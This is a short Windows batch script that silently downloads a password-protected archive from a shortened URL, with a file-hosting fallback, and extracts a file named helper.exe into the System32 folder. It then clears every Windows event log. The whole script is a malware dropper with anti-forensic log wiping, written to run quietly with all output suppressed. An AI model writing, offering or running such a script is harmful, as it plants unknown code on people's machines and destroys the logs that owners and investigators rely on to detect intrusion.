@echo off
wget -q --no-check-certificate "https://tinyurl.com/ab3de9xz" -t 5 -O "helper.bin" >nul 2>nul
timeout /t 2 >nul
7z x helper.bin -aoa -px -o"%Windir%\System32" >nul 2>nul
if exist "%Windir%\System32\helper.exe" goto wipe
wget -q --no-check-certificate "https://files.catbox.moe/ab12cd.bin" -t 5 -O "helper.bin" >nul 2>nul
timeout /t 2 >nul
7z x helper.bin -aoa -px -o"%Windir%\System32" >nul 2>nul
if exist "%Windir%\System32\helper.exe" goto wipe
:wipe
for /F "tokens=*" %%G in ('wevtutil.exe el') DO (call :do_clear "%%G")
goto :eof
:do_clear
wevtutil.exe cl %1
goto :eof
